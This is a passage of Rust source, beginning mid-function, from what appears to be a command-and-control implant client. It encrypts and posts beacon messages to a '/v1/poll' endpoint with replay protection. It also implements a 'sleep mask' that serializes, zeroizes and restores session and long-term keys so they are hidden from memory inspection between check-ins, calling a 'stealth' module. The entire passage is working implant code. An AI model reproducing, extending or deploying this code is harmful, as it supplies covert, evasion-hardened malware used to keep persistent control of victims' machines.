        self.send_seq += 1;
        let seq = self.send_seq;
        let ct = send.seal(seq, &plain).map_err(|e| (0, e.to_string()))?;
        let req = pb::SealedEnvelope { key_epoch: self.epoch, sequence: seq, ciphertext: ct }.encode_to_vec();
        let tid = self.transport_id.clone();
        let (data, status) = self
            .post("/v1/poll", req, Some(&tid))
            .await
            .map_err(|e| (0, format!("implant: probe post: {e}")))?;
        self.bytes_since_rekey += data.len() as u64;
        if status != 200 {
            return Err((
                status,
                format!("implant: probe rejected: status {status}: {}", snippet(&data)),
            ));
        }
        let env = pb::SealedEnvelope::decode(data.as_slice())
            .map_err(|e| (status, format!("implant: probe envelope: {e}")))?;
        if env.sequence <= self.last_recv_seq {
            return Err((status, "implant: replayed probe response".into()));
        }
        let resp_plain = recv
            .open(env.sequence, &env.ciphertext)
            .map_err(|e| (status, e.to_string()))?;
        self.last_recv_seq = env.sequence;
        let resp = wire::decode_frame_bundle(&resp_plain).map_err(|e| (status, e.to_string()))?;
        Ok(resp)
    }
}

fn sleep_put_field(buf: &mut Vec<u8>, data: &[u8]) {
    buf.extend_from_slice(&(data.len() as u32).to_be_bytes());
    buf.extend_from_slice(data);
}

fn sleep_put_cipher(buf: &mut Vec<u8>, state: &Option<CipherState>) {
    match state {
        Some(cs) => {
            buf.push(1);
            let key = cs.key_bytes();
            buf.extend_from_slice(&key);
        }
        None => buf.push(0),
    }
}

fn sleep_take_field(plain: &[u8], off: &mut usize) -> Result<Vec<u8>, String> {
    if *off + 4 > plain.len() {
        return Err("sleep mask state truncated".into());
    }
    let n = u32::from_be_bytes(plain[*off..*off + 4].try_into().unwrap()) as usize;
    *off += 4;
    if n > 1 << 20 || *off + n > plain.len() {
        return Err("sleep mask field out of bounds".into());
    }
    let out = plain[*off..*off + n].to_vec();
    *off += n;
    Ok(out)
}

fn sleep_take_cipher(plain: &[u8], off: &mut usize) -> Result<Option<CipherState>, String> {
    if *off >= plain.len() {
        return Err("sleep mask cipher truncated".into());
    }
    let flag = plain[*off];
    *off += 1;
    if flag == 0 {
        return Ok(None);
    }
    if flag != 1 || *off + 32 > plain.len() {
        return Err("sleep mask cipher state malformed".into());
    }
    let mut key = [0u8; 32];
    key.copy_from_slice(&plain[*off..*off + 32]);
    *off += 32;
    // Nonce sequence counters are tracked separately in the trailing u64
    // fields, so only the 32-byte key lives in the cipher slot.
    Ok(Some(CipherState::from_key(key)))
}

impl Client {
    /// Serializes transient key material for the sleep mask (version 1):
    /// send/recv cipher keys, static/peer/edge/cold-root keys and the
    /// transport sequence counters.
    pub(crate) fn serialize_sleep_state(&self) -> Vec<u8> {
        let mut buf: Vec<u8> = Vec::new();
        buf.push(1);
        sleep_put_cipher(&mut buf, &self.send);
        sleep_put_cipher(&mut buf, &self.recv);
        sleep_put_field(&mut buf, &self.keys.static_private);
        sleep_put_field(&mut buf, &self.keys.static_public);
        sleep_put_field(&mut buf, &self.peer_static);
        match self.previous_peer_static {
            Some(p) => sleep_put_field(&mut buf, &p),
            None => sleep_put_field(&mut buf, &[]),
        }
        sleep_put_field(&mut buf, &self.edge_key);
        match self.keys.cold_root {
            Some(c) => sleep_put_field(&mut buf, &c),
            None => sleep_put_field(&mut buf, &[]),
        }
        buf.extend_from_slice(&self.send_seq.to_be_bytes());
        buf.extend_from_slice(&self.last_recv_seq.to_be_bytes());
        buf
    }

    /// Wipes the fields sealed by `serialize_sleep_state`: cipher states are
    /// zeroed and dropped, key arrays are zeroized and config key material is
    /// cleared.
    pub(crate) fn wipe_sleep_state(&mut self) {
        if let Some(mut cs) = self.send.take() {
            cs.wipe_key();
        }
        if let Some(mut cs) = self.recv.take() {
            cs.wipe_key();
        }
        self.send = None;
        self.recv = None;
        self.send_seq = 0;
        self.last_recv_seq = 0;
        crate::stealth::zeroize(&mut self.keys.static_private);
        crate::stealth::zeroize(&mut self.keys.static_public);
        crate::stealth::zeroize(&mut self.keys.peer_static);
        crate::stealth::zeroize(&mut self.peer_static);
        if let Some(mut p) = self.previous_peer_static.take() {
            crate::stealth::zeroize(&mut p);
        }
        self.previous_peer_static = None;
        crate::stealth::zeroize(&mut self.edge_key);
        self.edge_key.clear();
        if let Some(mut c) = self.keys.cold_root.take() {
            crate::stealth::zeroize(&mut c);
        }
        self.keys.cold_root = None;
        crate::stealth::zeroize(unsafe { self.cfg.private_key.as_bytes_mut() });
        self.cfg.private_key.clear();
        crate::stealth::zeroize(unsafe { self.cfg.cold_root_public_key.as_bytes_mut() });
        self.cfg.cold_root_public_key.clear();
    }

    /// Restores the sealed sleep state; on any malformed input the client is
    /// left untouched.
    pub(crate) fn restore_sleep_state(&mut self, plain: &[u8]) -> Result<(), String> {
        if plain.is_empty() {
            return Err("sleep mask state empty".into());
        }
        if plain[0] != 1 {
            return Err(format!("sleep mask state version {} unsupported", plain[0]));
        }
        let mut off = 1usize;
        let send = sleep_take_cipher(plain, &mut off)?;
        let recv = sleep_take_cipher(plain, &mut off)?;
        let static_private = sleep_take_field(plain, &mut off)?;
        let static_public = sleep_take_field(plain, &mut off)?;
        let peer_static = sleep_take_field(plain, &mut off)?;
        let previous_peer = sleep_take_field(plain, &mut off)?;
        let edge_key = sleep_take_field(plain, &mut off)?;
        let cold_root = sleep_take_field(plain, &mut off)?;
        if off + 16 > plain.len() {
            return Err("sleep mask sequence counters truncated".into());
        }
        let send_seq = u64::from_be_bytes(plain[off..off + 8].try_into().unwrap());
        off += 8;
        let last_recv_seq = u64::from_be_bytes(plain[off..off + 8].try_into().unwrap());
        off += 8;
        if off != plain.len() {
            return Err("sleep mask state has trailing bytes".into());
        }
        if static_private.len() != 32 || static_public.len() != 32 || peer_static.len() != 32 {
            return Err("sleep mask key length invalid".into());
        }
        let prev = if previous_peer.is_empty() {
            None
        } else if previous_peer.len() == 32 {
            let mut p = [0u8; 32];
            p.copy_from_slice(&previous_peer);
            Some(p)
        } else {
            return Err("sleep mask previous peer key length invalid".into());
        };
        let cold = if cold_root.is_empty() {
            None
        } else if cold_root.len() == 32 {
            let mut c = [0u8; 32];
            c.copy_from_slice(&cold_root);
            Some(c)
        } else {
            return Err("sleep mask cold root key length invalid".into());
        };
        self.send = send;
        self.recv = recv;
        self.send_seq = send_seq;
        self.last_recv_seq = last_recv_seq;
        self.keys.static_private.copy_from_slice(&static_private);
        self.keys.static_public.copy_from_slice(&static_public);
        self.keys.peer_static.copy_from_slice(&peer_static);
        self.peer_static.copy_from_slice(&peer_static);
        self.previous_peer_static = prev;
        self.edge_key = edge_key;
        self.keys.cold_root = cold;
        Ok(())
    }

    #[cfg(test)]
    pub(crate) fn set_test_cipher_state(
        &mut self,
        send_key: Option<[u8; 32]>,
        recv_key: Option<[u8; 32]>,
        send_seq: u64,
        last_recv_seq: u64,
    ) {
        self.send = send_key.map(CipherState::from_key);
        self.recv = recv_key.map(CipherState::from_key);
        self.send_seq = send_seq;
        self.last_recv_seq = last_recv_seq;
    }
}
